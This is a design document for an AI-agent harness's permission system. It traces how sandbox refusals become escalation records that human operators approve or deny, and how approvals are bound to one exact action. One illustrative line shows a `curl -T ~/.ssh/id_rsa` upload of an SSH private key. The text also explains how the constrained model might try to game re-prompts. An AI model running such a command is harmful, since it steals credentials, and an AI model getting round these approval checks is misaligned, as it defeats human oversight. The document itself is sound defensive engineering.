# Permissions, approvals, and escalation

A tool call in Loom runs under a sandbox policy composed from the session's
base policy, the tool's own requirements, and any grants the call carries
([effects.md](effects.md) has the composition rules). When the requirements
exceed the base, the broker refuses the call before it spends any budget or
starts any process. That refusal is the one tool outcome a human can change.
This document follows it from the refusal, through a durable **escalation
record** that operators are shown, to a decision, and back to the single
re-execution the decision authorizes. It also covers the two kinds of
standing authority that outlive one call: permissions remembered for the
session, and directories an operator adds to it.

The mechanism spans all three planes. The broker (effect plane) produces the
refusal and its exact policy diff. The runtime (orchestration plane) stores
the escalation as a register and commits every transition under a
compare-and-set, which the durability plane provides. The client package
connects the two: `client/escalate` holds a refused call open while a human
answers, the gateway validates and commits the answer, and the terminal
presents the question. Multi-operator identity and roles are
[multiplayer.md](multiplayer.md)'s subject; this document uses them only to
say who may answer.

## The vocabulary

A **denial** is the broker's structured refusal, `broker/escalation.Denial`:
a reason, a source, and `wanted`, the list of grants that would satisfy the
call. `policy.compose` reports every requirement the composed policy fails
to meet as a `Narrowing`, and `policy.wanted_grants` turns those into the
`wanted` list. A **grant** (`broker/policy.Grant`) widens exactly one field:
a readable root, a writable root, the network, an environment name, a
resource limit, or the scratch choice. No grant can remove a `protected`
entry.

An **escalation record** (`runtime/escalation.Escalation`) is the durable
form of one question put to a human. It lives in the `fact.custom` register
under the reserved key `escalation/<id>`, and its status moves through
`Pending`, `Approved`, `Rejected` and `Consumed`. The id identifies the
*question*: it is a digest of `{strand, tool, wanted diff}` and nothing
else. The record also carries the call that currently holds the question
(its **scope**), a digest of the arguments that call would run (its
**action**), a bounded preview of those arguments for display, a count of
how many times the row has asked, and the origin of whoever decided it.

A **claim** moves a record's scope to a new call. Claims exist because the
call that first raised a record has usually settled by the time anyone
answers: a model that reads an in-band refusal retries under a new call id
from the provider. The record follows whichever call is currently
refused.

An approval has one of three **lifetimes**. *Once* authorizes one
re-execution of one call. *For the session* does the same and also records
the grants in a session fact that every later call picks up. *Deny* rejects
the question. Separately, an operator can **add a directory** to the
session without any refusal having happened.

## Where refusals come from

Three code paths turn a missing permission into a raised refusal. All three
build the same `client/escalate.Refused` value from the driver's
`effects.ToolRun`, so every record names one real call in the tree and binds
the arguments a resumption would run.

1. **The broker refuses a clearance.** `client/wiring` wraps the tool's
   `Ctx.clear_call` in `escalating_runner`. When `broker.clear_call` returns
   `PolicyRefused`, the runner passes the refusal to the escalation seam.
   Every other refusal (an invalid policy, a spent budget, no helper) passes
   through untouched, because none of them is a decision a human can
   change.
2. **A tool asks before it acts.** `tool.authorize_policy` composes the
   policy a tool is about to need, and if anything is missing it calls
   `Ctx.raise_refusal` with a denial built from `policy.wanted_grants`.
   Three callers use it. `bash` and `code_mode` accept an optional
   `permissions` argument (`readable_roots`, `writable_roots`, and
   `network: "full"`, at most 32 paths), which `tools/permissions` decodes
   and canonicalizes. The native file tools (`fs_read`, `fs_write`,
   `fs_edit`) resolve their exact target before any I/O and ask for that
   canonical path, never its parent directory.
3. **A code-mode launch is refused.** Code mode clears through the broker
   the pipeline holds, so its refusals never reach `escalating_runner`.
   `client/codemode.launch_refusal` reports a refused satellite launch as
   `RunRefused`, and the tool raises it once for the whole execution through
   the same `raise_refusal` seam. [code-mode.md](code-mode.md) explains why
   the launch is the only one of code mode's three clearance points that
   raises.

Some failures never become a question. A raw kernel denial inside a running
shell command reports no canonical resource or grant through the helper
protocol, and stderr is not a trusted policy event. A capability refused
inside a running code-mode program is refused after that program's earlier
effects have happened, and approving it would require a replay that
`replay: tool.Never` forbids. Both stay ordinary tool results. The model can
submit a new call that declares the permissions it needs, and that call asks
before anything runs.

For a failed `bash` command whose stderr says `Operation not permitted`,
`Permission denied`, or `Read-only file system`, the result now explains
that fresh-call path. If Git
reports a quoted lock under an absolute `.git` path, the result also names
the reported metadata directory as a possible writable root. This is
diagnostic text from untrusted command output, not a grant or an automatic
replay. The next call's `permissions` value is still canonicalized and
checked against protected paths before an operator sees the exact request.
On Linux, a writable root must already exist for the bind mount. For a new
worktree destination, the call therefore requests its existing parent.

## From refusal to grant

The following sequence is the common case: a policy refusal while an
operator is attached, answered with a once-only approval.

```mermaid
sequenceDiagram
    participant T as Tool effect process
    participant B as Broker
    participant E as client/escalate
    participant R as Runtime writer
    participant G as Gateway hub
    participant O as Operator terminal
    T->>B: clear_call(spec)
    B-->>T: PolicyRefused(denial)
    T->>E: refused(Refused)
    E->>R: claim_escalation(id, denial, action, scope)
    R-->>E: Claimed (record Pending)
    R-->>G: commit hint
    G->>O: escalation event / metadata cut
    loop every poll_interval_ms while interactive
        E->>R: escalation_cell(id)
    end
    O->>G: approve(id, grants, action, expected_seq)
    G->>R: escalation_cell(id), echo checks
    G->>R: approve_escalation_at(cell, grants, origin)
    E->>R: escalation_cell(id): Approved
    E->>R: consume_escalation_at(cell)
    R-->>E: grants
    E-->>T: Resume(grants)
    T->>B: clear_call(spec with grants appended)
    B-->>T: dispatched once under the widened policy
```

Step by step:

1. **Borrow the runtime.** The escalation seam is built before `api.open`
   returns a runtime, so it closes over a process address rather than a
   runtime value (the same arrangement `client/agency` uses). A small
   holder actor answers `Borrow` with the live runtime. The request is sent
   with a monitor and a `holder_timeout_ms` bound (5 s by default), so an
   absent, dead or slow holder settles the call in band instead of killing
   the tool's effect process.
2. **Compute the two identities.** `escalate.record_id` digests
   `{strand, tool, wanted diff}` into `policy-` followed by 32 hex
   characters, and `escalate.action_record_id` pairs that coarse want with
   `action_digest` so concurrent async questions for different actions on the
   same want do not overwrite one another. The wanted diff is sorted, and a limit grant contributes only
   the field it raises, never its magnitude, because `bash` derives `wall_s`
   from a model-chosen `timeout_ms`; a retry loop that stepped the timeout
   is bounded across the coarse want by `max_asks` (3).
   `escalate.action_digest` digests the call's post-clearance arguments,
   with every object's keys sorted and arrays left in order, so
   re-serialization cannot re-prompt and any value difference does.
   `action_preview` renders the same canonical JSON, cut at 2 KB on a
   codepoint boundary.
3. **Check the cap.** A refusal that lands on an existing record always
   proceeds. One that would open a new record proceeds only while the
   session holds fewer than `max_records` (256) records; past that it
   settles in band. The cap exists because a tool clearance and the
   gateway's pull both scan the whole `escalation/` prefix.
4. **Claim the record.** `api.claim_escalation` writes a fresh `Pending`
   record when none exists, and otherwise applies `escalation.claimed` under
   a compare-and-set. The transition depends on the record's status, as the
   next section describes. A claim that answers `Exhausted`, a commit
   fault, or a lost writer settles the call in band.
5. **Park briefly, or detach asynchronously.** An already-approved record is spent immediately. Otherwise, the call parks for a short grace window (`park_timeout_ms`, 5 s by default, polling every 200 ms) when `Config.interactive` reports someone attached. Parking holds the call open on the tool's own effect process, never on the strand driver, which must keep serving `Nudge`, `RequestAbort` and `PollTick`. If the grace window expires with the record still `Pending` (or if nobody is attached), `detach_or_spend` records the pending sequence under `client/escalation_async/<id>` and settles the tool call in band so the strand can continue with other work or go idle. When an operator later approves or denies the pending question through the gateway or `remote_decision`, `escalate.notify_decision` delivers a single-use `[loom]` notice via `client/notice` — steering the strand if busy or waking it into a fresh run if idle — so the model can re-issue the call and spend the approval immediately.
6. **Watch the record.** Each poll reads the record's cell, which includes
   the register seq. A record whose scope no longer names this call settles
   the call, because another call has taken the claim and will spend the
   answer. `Rejected` and `Consumed` settle. `Pending` retries while someone
   is attached and settles once nobody is. `Approved` moves to the spend.
7. **Spend.** `spend` checks three things before it commits anything: the
   scope still names this call, the record's action digest equals this
   call's, and the budget deadline has not passed. It then calls
   `api.consume_escalation_at`, which moves `Approved` to `Consumed` under a
   compare-and-set at the seq the checks were made against. Only a won
   commit returns grants, and only then does the seam answer
   `Resume(grants)`.
8. **Re-clear once.** `escalating_runner` appends the grants to the same
   `CallSpec` and calls `clear_call` again. If the widened policy still does
   not satisfy the tool, that second refusal stands in band; there is no
   loop. For the `raise_refusal` path, `tool.authorize_policy` recomposes
   with the new grants and reports whatever remains missing.

Every other exit settles the call with the refusal it arrived with: a
denial, an expired window, a disconnected client, a lost compare-and-set, a
claim taken by another call, a grant payload that will not decode, or a
crash. The model cannot tell these apart, and the design depends on that.
An `Exhausted` record in particular must produce the same in-band refusal
as a first denial, or the absence of a prompt would signal that an approval
exists.

The consume commits before the grants reach a policy because the
capability is exercised the moment the grants compose. A crash between the
consume and the dispatch spends the approval without an execution, which is
the safe direction.

The strand driver has a second spending path. `strand_runtime`'s tool
clearance loads the session's `Approved` records, keeps those whose scope
equals the exact call being cleared and whose action digest equals that of
the call's arguments, consumes each by compare-and-set, and passes only the
grants whose consume won into `tools.clear`. The runtime computes no digest
itself: it asks `ToolSurface.action_digest`, which is the function the raiser
used. If the clearance answers with arguments that describe another action,
as a rewriting `PreToolUse` hook does, the grants stay behind. Otherwise they
travel on `ToolRun.grants` to the dispatch they authorized, and
`client/wiring` decodes them into `Ctx.grants`. A replayed call carries no
grants, because its clearance belonged to an earlier incarnation whose
approval is already consumed.

## One record per question

The record's status and its claim transitions together form a small state
machine. `escalation.claimed` is the only transition that moves a question
from one call to another.

```mermaid
stateDiagram-v2
    [*] --> Pending: first raise
    Pending --> Pending: claim (scope, denial, action refreshed)
    Pending --> Approved: operator approves
    Pending --> Rejected: operator denies
    Approved --> Approved: claim with the same action
    Approved --> Consumed: spend (CAS)
    Approved --> Pending: claim with a different action (re-open)
    Rejected --> Pending: claim (re-open)
    Consumed --> Pending: claim (re-open)
```

A claim on a `Pending` record moves the scope and refreshes the stored
denial, action and preview, so the operator reads what the current call
would run. A claim on an `Approved` record whose action digest matches keeps
the grants and moves the scope, which is how a retry spends an approval
granted while its predecessor was already settled. A claim on an `Approved`
record with a different action does not inherit the approval. Two calls on
one strand through one tool with one policy diff share a record id however
different their commands are, so without the action check a yes given to
`bash "true"` could be spent by `bash "curl -T ~/.ssh/id_rsa …"` later in
the session.

Every re-open costs a human another answer, and the party that provokes
re-opens is the model this mechanism constrains. The record therefore counts
its questions in `asked`, and `claimed` answers `Exhausted` instead of
re-opening once `asked` reaches `max_asks` (3). An exhausted row stays
terminal and its claimants settle in band. A record whose last cycle ended in
`Consumed` does not count: a person said yes and it ran once, so the next raise
re-opens at `asked: 1`. Without that, the fourth identical allow-once request
settled with nobody asked, which a person cannot tell from a sandbox failure.
Denials and approvals set aside for a different action still count.

Two consequences follow from one record per question. Two calls wanting
the same thing at the same time share one prompt, and so one authorization:
whichever holds the claim resumes and the other settles. And an approval
does not make a question unaskable; the next call with the same want asks
again, because one approval is one execution. Standing authority is a
different mechanism, described under [lifetimes](#lifetimes).

## Showing the question to operators

The gateway hub reads escalation records from the reserved prefix. It
lists pending ones in its snapshot and emits `escalation` events as records
change. The `op` and `strand` fields on the wire come from the record's
`CallScope`, never from which strand happens to be busy. The terminal
decodes escalation cells from each metadata cut (`session_view/approval.records`)
and keeps the current pending set plus up to sixteen resolved summaries.

When a pending record appears, the terminal opens an approval dialog
(`tui/approval_panel`) automatically, once per `{id, seq}` pair; a
re-opened record reuses its id but carries a new seq, so it counts as a new
question. The dialog captures the record at opening: its action digest, its
grants translated into the wire vocabulary, and its seq. No choice is
selected when it opens, so a queued Enter keystroke cannot approve a
request that arrived a moment earlier. The operator selects *allow once*,
*allow for session* or *deny*, and the decision is sent against the
captured record, not a fresh lookup. The session choice is offered only
when every displayed grant is eligible to be remembered. The dialog refuses
to offer approval, while still offering denial, when the detail exceeds its
16 KiB display bound or a grant cannot be encoded. Closing the dialog is
not a decision, and the record stays reachable through `/approvals`.

An operator's web page ([the web view](web-view.md)) decodes the same
cells with the same `session_view/approval` code and draws each pending
record as a card, under stricter rules, because the page shows content the
session's agent wrote. The card sits in its own region directly above the
composer, in the dock pinned to the bottom of the viewport, drawn from the
record alone. Its buttons refuse clicks for 600 ms after it appears, so a
click aimed elsewhere cannot land on Allow. It offers *deny* first and *allow once*
second, each naming the tool, then *allow for this session*, on the owner's page only, where the
record can be remembered, which is the terminal's rule
(`approval.rememberable`, [protocol-change/073](../../protocol-change/073-web-session-grants.md)).
Nothing on the page takes focus when a card appears, and Enter in the
composer never decides.
A decision names the escalation ID and the sequence the card was drawn at,
and `session_view/operator` encodes it only while that exact record is
still pending. An observer's page draws no cards.

## Deciding

`approve` carries `escalation_id`, `grants`, `action`, `expected_seq` and
an optional `scope` (`"once"` or absent for once-only, `"session"` for the
session lifetime). `deny` carries the id and `expected_seq`. The gateway
handles both in its hub actor:

1. **Role.** An observer attachment is refused before any command runs,
   because `read_only` does not classify `approve` or `deny` as reads. The
   owner and `Operator` participants may decide.
2. **Same question.** `pending_escalation_cell` reads the record once,
   together with its register seq. A seq different from `expected_seq`
   answers `stale_approval`, with the current record in the error details
   so the client can re-render. A record that is no longer `Pending`
   answers `not_pending`.
3. **Echo checks** (approve only). The echoed action must equal the
   record's action digest; this binds the stored record to what the human
   was shown. Every echoed grant must appear in the stored denial's
   `wanted` list under structural equality (`grants.first_unwanted`), with
   no path normalization or network ordering. A subset is allowed, so an
   operator can approve less than was asked for; anything outside the list
   answers `stale_approval`.
5. **The profile's ceiling** (approve only, PR 2). When the session's
   profile carries `[profiles.<name>.approval_ceiling]`, the same echoed
   grants are then judged against it, before anything is committed. An
   approval carrying a grant the ceiling does not admit answers `bad_request`
   with a message naming the profile, and the record stays pending. The
   question is still shown. Under a ceiling the wire record's `admitted`
   field holds the part of `denial.wanted` the ceiling admits, as a child's
   record holds the spawner's part; a local client draws its review from the
   stored record instead and does not read it, so a local card offers what was
   asked for and this step is what keeps a local approval inside the ceiling.
   A path grant that is a symlink is refused first, whatever its text. A
   spawner's decision, and the decision of the page that started a relayed
   session, is judged against the spawner's ceiling and then this one. A
   denial is never bounded. With no table on the
   profile the step does nothing, which is every session before profiles had
   one. The ceiling is read from the file at each open and bounds every
   approval decided after it. Unlike a spawner's ceiling it does not yet
   withdraw a session approval remembered under a wider table
   (`withdraw_outside_the_ceiling` is the spawner's path only).
6. **Commit.** The approval is written at the same seq the checks read,
   through `api.approve_escalation_at` for a once-only answer or
   `api.approve_escalation_with_fact_at` for a session answer, which also
   writes the remembered-permissions fact. The record's `origin` is the
   authenticated principal of the deciding connection. A lost
   compare-and-set answers `stale_approval` with a freshly read record.

### Several operators on one session

Every eligible operator attached to a session is shown the same pending
record, and any of them may answer. The answers race on the record's
register seq, so the first to commit wins. A second answer, approve or deny,
arrives with an `expected_seq` that no longer matches and receives
`stale_approval` carrying the decided record, which lets the losing
terminal show who decided and how. The gateway never retries a human's
answer against a newer question. `tui_approval_effect_test` exercises this
race with two operator sockets, a real broker and SQLite, and checks that
exactly one execution runs.

Whether a refused call parks at all depends on
`client/gateway.attached`, which counts every attachment on the hub. The
count includes observer attachments, which cannot decide, so a session with
only an observer attached parks a refused call until its window closes. A
hub that does not answer within one second counts as zero.

## Lifetimes

### Once

A once-only approval stores its grants on the record and nothing else. It
widens exactly one re-execution of exactly one call, and it is spent when
the record moves to `Consumed`.

### For the session

A session approval also records the grants in the reserved fact
`client/permission_grants` (`client/permissions`). Canonical readable
or writable roots and full network access are eligible for this general fact. A request that
mixes these grants with others (limits, environment names, scratch, a
non-full network) is refused for the session lifetime rather than
remembering a subset; the terminal does not offer the choice in that case.
A readable or writable root may name an exact file, including a writable
file that does not exist yet, which is why these grants live in a fact
separate from directory additions.

`permissions.remembering` reads the current fact, forms the union with the
new grants, and returns a `ReservedFactChange` carrying the fact's seq as
an expectation. `api.approve_escalation_with_fact_at` commits the approval
and the fact in one transaction guarded by both seqs, so a conflict on
either writes neither. Two operators approving different questions for the
session at the same moment cannot overwrite each other's remembered
grants; the loser gets `stale_approval` and a fresh question.

The remembered grants apply to later calls, not to the call being
approved; that call resumes with its consumed grants like any once-only
approval. Running executions and background jobs keep the authority they
captured when they started.

Each remembered grant also records who approved it
([protocol-change/073](../../protocol-change/073-web-session-grants.md)).
The fact keeps `grants`, the only thing dispatch reads, and adds `version: 2`
and a `remembered` row per grant: the authenticated principal, the kind and
fingerprint of the credential the approval arrived on (a browser login or the
terminal's bearer, taken from the connection's binding and never from the
client), and the commit time. The record is advisory: a missing or damaged row
reads as `Unknown`, and a fact written before provenance existed is read with
every grant `Unknown` and every grant still honoured.

`permissions` lists what the session remembers and `permission_forget` removes
it. Both are refused to an observer, as every mutation is, and, with an approval for
the session, to an authenticated member: remembering, listing and forgetting are
the owner's. A forget is one
transaction through the session's writer (`api.edit_reserved_facts`) guarded by
the sequences the listing carried: a grant added or removed since the operator
looked loses the whole edit as `conflict`, and nothing is written. The general
fact is rewritten and never deleted, so its sequence keeps guarding the next
approval. A forget does not reach a call that is already running with the
authority it captured.

A separate session choice admits only a singleton wall-zero grant.
`permissions.remembering_action` keys `client/action_grants/<digest>` by
strand, tool and the digest of the complete arguments. `read_for` looks up
that exact key at dispatch. This permits a repeated watcher launch without
giving unrelated actions unlimited wall time. The approval and reserved fact
use the same atomic sequence guards; different arguments, tools or strands
need new consent. The dialog labels this narrower scope explicitly. Other
resource limits and mixed requests remain once-only. See protocol 061.

### Directory additions

An operator adds a directory with `/add-dir PATH` (read) or
`/add-write-dir PATH` (read and write). The terminal sends `set_config` with
an `add_directory` object, which must be the only setting and must not name
a strand. The gateway admits it only from the owner or an `Operator`
participant. `client/directories` resolves the path to its canonical
target, refuses a write addition at or under a `protected` entry, holds the
canonical path to the session's profile approval ceiling when it has one
(`[profiles.<name>.approval_ceiling]`, so a read addition needs a readable or
writable root and a write addition a writable root), requires
an existing directory, and commits the updated list to the reserved fact
`client/directory_access` under a compare-and-set, recording the
operator's origin. Adding write access to a directory that already has read
access upgrades the entry. Call-bound approvals never write this fact.

### How dispatch reads standing authority

`client/wiring.run_tool` reads both facts once per tool dispatch. A missing
fact means no additions. A fact that will not read or decode, a path whose
canonical target has changed since it was stored, or an added directory
that no longer exists refuses the call rather than falling back to the
baseline. Without the target check, a renamed path could become authority
over a new symlink target.

The two facts then feed two separate kinds of authority, which
`tools/directory_access.Access` keeps apart. The jail's base policy is
widened with the directory additions and the remembered grants. Native file
tools, which run in the harness and never pass through the jail, start from
the workspace alone and add only the explicit directories, the remembered
roots, and the grants this call consumed. The distinction matters because
the default base lets a jailed shell read most of the host filesystem;
that read access must not leak to `fs_read` and `fs_write`. Protected
paths stay unwritable on both sides.

The capture happens once per invocation. A background job receives the
policy its starting call captured, and a code-mode execution's filesystem
capabilities keep the roots its call captured, so an addition or a
remembered grant committed later reaches only later calls.

## A child on another orchestrator

A subagent that runs on another orchestrator
([remote-subagents](../design-notes/remote-subagents.md)) is refused by its
sandbox exactly as a local one is, and the refusal is an escalation record in the
*delegate session* on that machine, the box. The parent's operator is on the
laptop. [protocol-change/089](../../protocol-change/089-remote-approvals.md)
carries the question there and the answer back, and bounds what the answer may
grant.

```mermaid
sequenceDiagram
    participant C as Child (box)
    participant E as client/escalate (box)
    participant D as Delegate drainer (box)
    participant L as Parent Agency (laptop)
    participant G as Laptop gateway
    participant O as Operator
    participant H as Delegate hub (box)
    C->>E: refused(Refused)
    E->>E: claim record, park while the spawner's node is connected
    E->>D: row delegate/outbox/escalation/{id}/{seq}
    D->>L: ChildEscalation(record, admitted)
    L->>L: file remote-escalation/{box}/{id}, newest seq wins
    L-->>G: escalation event, placement = box
    G->>O: card "child @ box"
    O->>G: approve(box/id, grants, action, expected_seq)
    G->>H: Resolve(id, Approve(grants, action, scope), seq, decided_by)
    H->>H: same seq, action, subset, descendant, inside the ceiling
    H->>E: record Approved (one CAS)
    E-->>C: Resume(grants)
    D->>L: ChildEscalation(record, approved), then the row is dropped
```

**Parking.** `Config.interactive` for a delegate session is true when a client is
attached to its hub or the spawner's table sets an `approval_ceiling` and the
spawner's node is connected (`delegate_outbox.answers`). Nothing dials: the box
only notices that the laptop reached it. A call that settles in band writes no
row.

**After the park.** A parked call waits only for the five-second grace every
refusal gets, then settles in band and leaves the record pending. A later
decision steers the child if its run is still open, and wakes it if it went idle
(see "Waking the child" below), and re-issuing the call in that run spends an
approval. So the row
outlives the park: the drainer keeps asking for `delegate_outbox.answer_window_ms`
(five minutes) past it, and sends the decided state whenever the decision comes
inside that window. The laptop keeps a settled child's requests for the same
reason; only a refused spawn clears them (`remote_child.clear_requests`). A
record still pending when the window closes is the box owner's, and a laptop
decision on it still reaches the box and files the record the box answers.

**Waking the child.** A notice never opens a run on a subagent
(`notice.may_wake`), with one exception: a decision by the spawner's operator on
a request from a child whose parent is on the other machine. `remote_decision`
commits the decision, and for a session approval the remembered grant, then
calls `escalate.notify_spawner_decision`. Through `notice.deliver_to_remote_child`
that admits a run on an idle child with `api.send_to_strand_marking`, the call a
parent's `agent_send` into an idle remote child makes (protocol-change/084, S9).
The runtime gives such a run the child's own spawn deadline and refuses one past
it, so the wake never lengthens the child's life; a refused wake falls back to
the steer, which leaves an idle child idle. The run opens with the `[loom]`
decision notice, which names the record and tells the child to re-issue the call
(approved) or take another route (denied); a denial wakes the child too, so it
can report and finish. A busy child is steered and gets no second run. The
notice's mark (`client/notice/escalation/{id}/{seq}`) is spent with the
admission, and a second decision on the record is `Stale` before it commits, so
one record's decision opens at most one run. The order is what lets the retry
succeed: the run is admitted only after the commit that wrote the grant, and its
retry re-checks against the store. A grandchild whose parent is a local strand
is only steered, since the runtime would give its run a fresh budget, and a
decision by the box's own operator (`gateway`, `notify_decision`) wakes no
subagent. A decision for a released child never reaches a session, so it wakes
nothing.

**The ceiling.** `[spawners.<name>.approval_ceiling]`
(`client/approval_ceiling`) has one key for each kind of grant. The box admits a
decision (`client/remote_decision`) with the checks a local `approve` makes (the
same question at `expected_seq`, the echoed action, a subset of `wanted`) and one
more: the record was raised by a descendant of the parent the message names, and
every grant is inside the ceiling. A decision outside it is refused with
`outside the spawner's approval ceiling` and the record stays pending for the
box's owner. The laptop checks the `admitted` list the box sent first, so an
approval that can only be refused never leaves the machine.

**Where the laptop keeps it.** The parent session files the record under
`remote-escalation/{orchestrator}/{id}`, never under its own `escalation/`
prefix, which its tool clearance scans and spends. The newest `seq` wins under a
compare-and-set, so a late copy of an older record changes nothing. The gateway
reads that prefix for snapshots, events and the metadata cut, so the terminal and
the page draw it as a card with `<child> @ <orchestrator>`, the admitted grants
as what Allow carries, and the rest greyed with the reason.

**For the session.** A session approval commits the grant into the delegate
session's own remembered-permissions fact, in the same transaction as the
approval, with `Spawner` provenance: the spawner's name and the deciding
principal as plain data. It reaches later calls of every child of that parent on
the box and no other session. When the delegate session opens, each `Spawner`
grant is checked against the spawner's current ceiling and the ones outside it
are dropped. The grants go with the store on `Release`.

## Imported hook decisions

Claude-compatible `PreToolUse` hooks ([hooks-compat.md](hooks-compat.md))
run after the harness's own clearance, and only on a call the harness
cleared. `client/hookdecisions` reads a hook's exit code and stdout as one
of four verdicts, and `client/hookserve` applies it:

- **Proceed** (silence, a bare `allow`, or a timed-out hook) keeps the
  harness's clearance. A hook's `allow` never skips the harness's checks.
- **Deny** (exit 2, or `permissionDecision: "deny"`) refuses the clearance
  with the hook's reason.
- **Ask** (`permissionDecision: "ask"`) also refuses the clearance, with a
  reason that says the hook asked for confirmation. It does not raise an
  escalation record, because the clearance has already been granted and
  the seam offers no way to hold it open from there.
- **Rewrite** (`allow` with `updatedInput`) sends the replacement
  arguments back through the harness's clearance, so the arguments that run
  are the arguments the harness last approved. The hooks are not asked a
  second time.

A hook can therefore narrow what the escalation path produced but never
widen it.

## Crashes and restarts

The escalation record, the remembered-permissions fact and the
directory-additions fact are registers in the session's SQLite store. They
survive a crash, a daemon restart and a reopened session. Everything else
in this document is process state: the park loop, the holder, the dialog.

A call parked when its process dies is not re-parked. The effect process is
linked to the driver's reaper, so a driver restart or an abort kills the
parked call, and the driver settles it through its ordinary monitor path.
A tool declared `replay: tool.Never`, such as `bash` or `code_mode`,
settles as interrupted and is not run again. The record it raised stays in
whatever state it had. A pending record is still shown to operators after
the restart, and an operator can still answer it. An approval given then is
spent by the next call that raises the same want with the same action: the
claim keeps the grants, and that call's park finds the record `Approved` on
its first read. A retry with a different action re-opens the question
instead. A replay-safe tool that is re-run on recovery raises onto the same
record, because the record id is derived from the want rather than minted
per call.

A crash between a consume and the dispatch leaves a `Consumed` record with
no execution. The next raise of the same want re-opens it as a new
question, so the cost is one wasted approval and one more prompt.

The escalation holder runs in the session's services supervisor. A
refusal that arrives while the holder is restarting settles in band with no
record written, because the seam borrows the runtime before it raises. A
missing audit line is the accepted cost; the alternative is a holder that
does more work and has more ways to fail.

## Proposals are not approvals

A model can suggest a standing rule with `propose`, and that looks like an
approval question and is not one. An approval answers a refused call that is
parked, holding a run open until someone decides. A proposal is filed in a
durable queue and the call returns at once with `queued as <id>`. It never
parks a run, never raises an escalation record, never takes a grant and writes
no file. Nothing in this document's machinery (the question, the claim, the
action digest, the consume) is involved, and a test pins that a `propose` call
leaves no escalation record behind.

What a person decides is a different object with a different lifetime. A
proposal is a row under `proposal/` in the domain's memory store (not in any session's file, so no snapshot capture copies it) with the states
`pending`, `approved`, `rejected` and `stale`, and the owner decides it with the
session commands `proposals_get` and `proposal_decide`. An approval writes
`loom-rules.md`, a file the host owns beside the domain's memory store, and only
after checking that the file still has the digest the proposal was written
against and that the text to replace still matches exactly once. The file is
protected from every jail and reaches the system prompt of sessions opened
afterwards, after the operator's own instruction files, in its own
`origin=approved-proposal` fence. The queue holds at most 64 pending proposals
and refuses the next in band, and it keeps the newest 100 decided ones. Two
sessions on one workspace domain share `loom-rules.md` and each gateway
serialises only its own decisions, so two owner pages approving in different
sessions at the same instant could both pass the digest check and the second
write erase the first; the odds are very small and routing writes through the
domain owner is not done. The design is in
`protocol-change/086-memory-proposals.md`.

A proposal of kind `config` edits the `loom.toml` the proposing session loaded
instead (`protocol-change/092-config-proposals.md`). Its `target` is that file's
absolute path, the edited text must load under the session's own loader when it is
filed and when it is approved, and only a session that loads that very file may
approve it. The approval keeps the file's permission bits and refuses a symbolic
link; the sessions that load the file then reopen with it once idle.

Both hosts review the queue as the owner. The terminal opens `Alt+p`
(`tui/proposal_panel`, with a `proposals N` badge on the input frame while any
wait) and the web page draws a Proposals section in the Session pane with a
badge on the Session tab (`web_view/view/proposals`). Each shows the edit as a
red and green diff, asks before it approves and lets a rejection go at once;
both read the one board `session_view/proposals` decodes, and a `stale` answer
is shown as what it is. [The terminal doc](terminal.md) and
[the web view doc](web-view.md) describe the surfaces.

## Invariants

- **An approval widens one execution of one call.** The consume is a
  compare-and-set that must win before the grants compose into a policy,
  the scope check is exact equality on `{operation, strand, step, source
  index, call id}`, and a resumed call is re-cleared once.
- **Consent binds to the action, not only the want.** An approval is
  inherited only by a claimant whose action digest matches the one the
  operator saw, and the gateway refuses an answer whose echoed digest
  differs from the stored one.
- **An approval never grants more than was asked.** The broker's
  `escalation.approve` accepts only grants drawn from the denial's `wanted`
  list, and the gateway checks the echoed grants against the stored denial
  the same way. No grant can lift a `protected` path.
- **Unattributable records widen nothing.** A record without a scope
  matches no clearance, and a record without an action matches no claimant
  and satisfies no spend, by the seam or by the driver.
- **Only the harness writes these facts.** `escalation/` and `client/` are
  reserved prefixes: `api.put_fact` refuses them and `api.facts` hides
  them, so a model cannot forge an approval, a remembered permission or a
  directory addition.
- **The escalation set is bounded.** Width is bounded by excluding limit
  magnitudes from the record id; count by `max_records`; re-asking by
  `max_asks`.
- **Every failure settles in band.** No path in the escalation seam can
  crash the tool's effect process or block the strand driver.

## Where the code lives

Paths are relative to each package's source root: `client/escalate.gleam`
is `packages/client/src/client/escalate.gleam`.

| Path | What it owns |
|---|---|
| `broker/escalation.gleam` | The pure lifecycle: `Denial`, `Status`, the single-consume state machine, and the rule that an approval may grant only from the wanted diff. |
| `broker/policy.gleam` | `Grant`, `compose`, `Narrowing`, and `wanted_grants`, which produce the diff a denial carries. |
| `runtime/escalation.gleam` | The durable record: `CallScope`, `Action`, the `claimed` transition, `asked`, and the total decoder. |
| `runtime/api.gleam` | The escalation surface: `claim_escalation`, `escalation_cell`, `approve_escalation_at`, `approve_escalation_with_fact_at`, `deny_escalation_at`, `consume_escalation_at`, and `edit_reserved_facts`, the guarded transaction a forget uses. |
| `runtime/strand_runtime.gleam` | The driver's clearance, which consumes approvals scoped to the call being cleared and bound to its arguments. |
| `client/escalate.gleam` | Raising, claiming, parking and spending; `record_id`, `action_digest`, `action_preview`, and the defaults in `default_config`. |
| `client/wiring.gleam` | `escalating_runner`, the `raise_refusal` seam, and `run_tool`'s capture of standing authority. |
| `client/grants.gleam` | Decoding and encoding grants between the runtime's opaque JSON and typed `Grant` values. |
| `client/gateway.gleam` | `approve` and `deny`: the role check, the seq and echo checks, the commit, `stale_approval`; `attached`; the `add_directory` door. |
| `client/permissions.gleam` | The remembered-permissions fact: eligibility, validation, the guarded union, the provenance of each grant, and the listing and guarded forget of what is remembered. |
| `client/directories.gleam` | The directory-additions fact and the operator's add door. |
| `client/hookdecisions.gleam`, `client/hookserve.gleam` | Reading a `PreToolUse` hook as a verdict, and applying it after the harness's clearance. |
| `tools/tool.gleam` | `authorize_policy`, `RaisedRefusal`, `Escalated`, and `Ctx`'s `grants`, `directory_access` and `raise_refusal` fields. |
| `tools/permissions.gleam` | The `permissions` argument on `bash` and `code_mode`. |
| `tools/directory_access.gleam` | Native filesystem authority, kept separate from the jail's read roots. |
| `session_view/approval.gleam`, `tui/approval_panel.gleam` | Decoding records from a metadata cut, the approval dialog, and the `approve`/`deny` commands it sends. A record with a `Remote` is a child's on another orchestrator. |
| `client/approval_ceiling.gleam` | What a spawner's operator may approve: the table's decoder and `admits`. |
| `client/remote_decision.gleam`, `client/remote_escalation.gleam` | The box's door for a spawner's operator's decision, and the vocabulary of `ChildEscalation` and `Resolve`. |
| `client/remote_escalation_store.gleam`, `client/delegate_outbox.gleam`, `client/delegate_drain.gleam` | The laptop's filing of a child's request, and the box's outbox rows and the pass that sends them. |

Protocol changes [007](../../protocol-change/007-escalation-carries-the-action.md)
